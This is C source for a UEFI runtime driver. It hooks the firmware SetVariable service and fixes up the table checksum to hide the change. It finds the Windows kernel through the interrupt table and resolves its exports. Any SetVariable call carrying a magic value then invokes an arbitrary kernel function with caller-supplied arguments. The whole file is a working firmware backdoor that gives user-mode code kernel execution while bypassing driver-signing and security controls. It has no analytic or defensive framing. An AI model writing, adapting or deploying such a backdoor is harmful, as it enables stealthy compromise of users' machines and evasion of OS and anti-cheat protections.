#include <Uefi.h>
#include <Library/UefiBootServicesTableLib.h>
#include <Library/UefiRuntimeServicesTableLib.h>
#include <Library/UefiLib.h>
#include <Library/BaseMemoryLib.h>
#include <Library/BaseLib.h>

#define CMD_MAGIC   0x12345678
#define MAX_ARGS    8

typedef struct {
    UINT32  Magic;
    CHAR16  FunctionName[64];
    UINT32  ArgCount;
    UINT64  Args[MAX_ARGS];
    UINT64  ReturnValue;
    UINT32  Status;
} CALL_COMMAND;

#pragma pack(push, 1)
typedef struct {
    UINT16 Limit;
    UINT64 Base;
} IDTR;

typedef struct {
    UINT16 OffsetLow;
    UINT16 Selector;
    UINT8  IST;
    UINT8  TypeAttr;
    UINT16 OffsetMid;
    UINT32 OffsetHigh;
    UINT32 Reserved;
} IDT_ENTRY;
#pragma pack(pop)

typedef struct {
    UINT32 VirtualAddress;
    UINT32 Size;
} PE_DATA_DIRECTORY;

typedef struct {
    UINT32 Characteristics;
    UINT32 TimeDateStamp;
    UINT16 MajorVersion;
    UINT16 MinorVersion;
    UINT32 Name;
    UINT32 Base;
    UINT32 NumberOfFunctions;
    UINT32 NumberOfNames;
    UINT32 AddressOfFunctions;
    UINT32 AddressOfNames;
    UINT32 AddressOfNameOrdinals;
} PE_EXPORT_DIRECTORY;

// Function pointer types
typedef UINT64 (EFIAPI *fn_MmGetSystemRoutineAddress)(void *Name);
typedef UINT64 (*fn_generic)();

// Stored state
static fn_MmGetSystemRoutineAddress gMmGetSystemRoutineAddress = NULL;
static BOOLEAN gInitialized = FALSE;

// Original SetVariable
static EFI_SET_VARIABLE gOrigSetVariable = NULL;

// -------------------------------------------------------------------
// Find ntoskrnl base via IDT
// -------------------------------------------------------------------
static UINT64 FindNtoskrnlBase(void)
{
    IDTR idtr;
    AsmReadIdtr((IA32_DESCRIPTOR *)&idtr);

    IDT_ENTRY *idt = (IDT_ENTRY *)idtr.Base;

    // Page fault handler (0x0E) points into ntoskrnl
    UINT64 handler = (UINT64)idt[0x0E].OffsetLow
                   | ((UINT64)idt[0x0E].OffsetMid  << 16)
                   | ((UINT64)idt[0x0E].OffsetHigh  << 32);

    if (!handler)
        return 0;

    // Page-align and scan backwards for MZ header
    UINT64 addr = handler & ~0xFFFULL;

    for (UINT32 i = 0; i < 0x400; i++) {
        if (*(UINT16 *)addr == 0x5A4D) {
            UINT32 peOff = *(UINT32 *)(addr + 0x3C);
            if (peOff < 0x1000 && *(UINT32 *)(addr + peOff) == 0x00004550) {
                return addr;
            }
        }
        addr -= 0x1000;
    }

    return 0;
}

// -------------------------------------------------------------------
// Parse PE export table to find a function by name
// -------------------------------------------------------------------
static UINT64 GetExportByName(UINT64 base, const char *targetName)
{
    UINT32 peOff = *(UINT32 *)(base + 0x3C);
    UINT64 peHdr = base + peOff;

    // Optional header starts at PE + 0x18, export dir is data directory[0]
    // For PE32+: optional header offset 0x70 = NumberOfRvaAndSizes
    //            data directories start at 0x78
    //            export directory = data directory[0]
    UINT32 exportRva  = *(UINT32 *)(peHdr + 0x18 + 0x70);
    UINT32 exportSize = *(UINT32 *)(peHdr + 0x18 + 0x74);

    if (!exportRva || !exportSize)
        return 0;

    PE_EXPORT_DIRECTORY *exports = (PE_EXPORT_DIRECTORY *)(base + exportRva);

    UINT32 *names    = (UINT32 *)(base + exports->AddressOfNames);
    UINT16 *ordinals = (UINT16 *)(base + exports->AddressOfNameOrdinals);
    UINT32 *funcs    = (UINT32 *)(base + exports->AddressOfFunctions);

    for (UINT32 i = 0; i < exports->NumberOfNames; i++) {
        const char *name = (const char *)(base + names[i]);

        // strcmp
        const char *a = name;
        const char *b = targetName;
        while (*a && *b && *a == *b) { a++; b++; }
        if (*a == *b) {
            UINT32 rva = funcs[ordinals[i]];
            // Check for forwarded export
            if (rva >= exportRva && rva < exportRva + exportSize)
                continue;
            return base + rva;
        }
    }

    return 0;
}

// -------------------------------------------------------------------
// Initialize: find ntoskrnl + resolve MmGetSystemRoutineAddress
// -------------------------------------------------------------------
static BOOLEAN DriverInit(void)
{
    UINT64 ntBase = FindNtoskrnlBase();
    if (!ntBase)
        return FALSE;

    UINT64 mmGet = GetExportByName(ntBase, "MmGetSystemRoutineAddress");
    if (!mmGet)
        return FALSE;

    gMmGetSystemRoutineAddress = (fn_MmGetSystemRoutineAddress)mmGet;
    gInitialized = TRUE;

    return TRUE;
}

// -------------------------------------------------------------------
// Resolve and call a kernel function by name
// -------------------------------------------------------------------
static void HandleCall(CALL_COMMAND *cmd)
{
    if (!gInitialized) {
        cmd->Status = 0;
        return;
    }

    // Build UNICODE_STRING for MmGetSystemRoutineAddress
    // MmGetSystemRoutineAddress expects PUNICODE_STRING
    typedef struct {
        UINT16  Length;
        UINT16  MaximumLength;
        CHAR16 *Buffer;
    } UNICODE_STR;

    UNICODE_STR ustr;
    UINT32 len = 0;
    while (cmd->FunctionName[len] && len < 63) len++;

    ustr.Length        = (UINT16)(len * sizeof(CHAR16));
    ustr.MaximumLength = (UINT16)((len + 1) * sizeof(CHAR16));
    ustr.Buffer        = cmd->FunctionName;

    UINT64 func = gMmGetSystemRoutineAddress(&ustr);
    if (!func) {
        cmd->Status = 0;
        return;
    }

    fn_generic fn = (fn_generic)func;

    switch (cmd->ArgCount) {
    case 0:
        cmd->ReturnValue = fn();
        break;
    case 1:
        cmd->ReturnValue = ((UINT64(*)(UINT64))fn)(
            cmd->Args[0]);
        break;
    case 2:
        cmd->ReturnValue = ((UINT64(*)(UINT64,UINT64))fn)(
            cmd->Args[0], cmd->Args[1]);
        break;
    case 3:
        cmd->ReturnValue = ((UINT64(*)(UINT64,UINT64,UINT64))fn)(
            cmd->Args[0], cmd->Args[1], cmd->Args[2]);
        break;
    case 4:
        cmd->ReturnValue = ((UINT64(*)(UINT64,UINT64,UINT64,UINT64))fn)(
            cmd->Args[0], cmd->Args[1], cmd->Args[2], cmd->Args[3]);
        break;
    default:
        cmd->Status = 0;
        return;
    }

    cmd->Status = 1;
}

// -------------------------------------------------------------------
// Hooked SetVariable
// -------------------------------------------------------------------
static EFI_STATUS EFIAPI HookedSetVariable(
    IN CHAR16   *VariableName,
    IN EFI_GUID *VendorGuid,
    IN UINT32    Attributes,
    IN UINTN     DataSize,
    IN VOID     *Data)
{
    if (DataSize == sizeof(CALL_COMMAND) && Data) {
        CALL_COMMAND *cmd = (CALL_COMMAND *)Data;

        if (cmd->Magic == CMD_MAGIC) {
            // Init command
            if (cmd->FunctionName[0] == L'!' && cmd->FunctionName[1] == 0) {
                cmd->Status = DriverInit() ? 1 : 0;
                return EFI_SUCCESS;
            }

            // Function call
            HandleCall(cmd);
            return EFI_SUCCESS;
        }
    }

    return gOrigSetVariable(VariableName, VendorGuid, Attributes, DataSize, Data);
}

// -------------------------------------------------------------------
// Entry point
// -------------------------------------------------------------------
EFI_STATUS EFIAPI DriverEntry(
    IN EFI_HANDLE        ImageHandle,
    IN EFI_SYSTEM_TABLE *SystemTable)
{
    gOrigSetVariable = gRT->SetVariable;
    gRT->SetVariable = HookedSetVariable;

    // Recalculate CRC32
    gRT->Hdr.CRC32 = 0;
    gBS->CalculateCrc32((UINT8 *)gRT, gRT->Hdr.HeaderSize, &gRT->Hdr.CRC32);

    return EFI_SUCCESS;
}
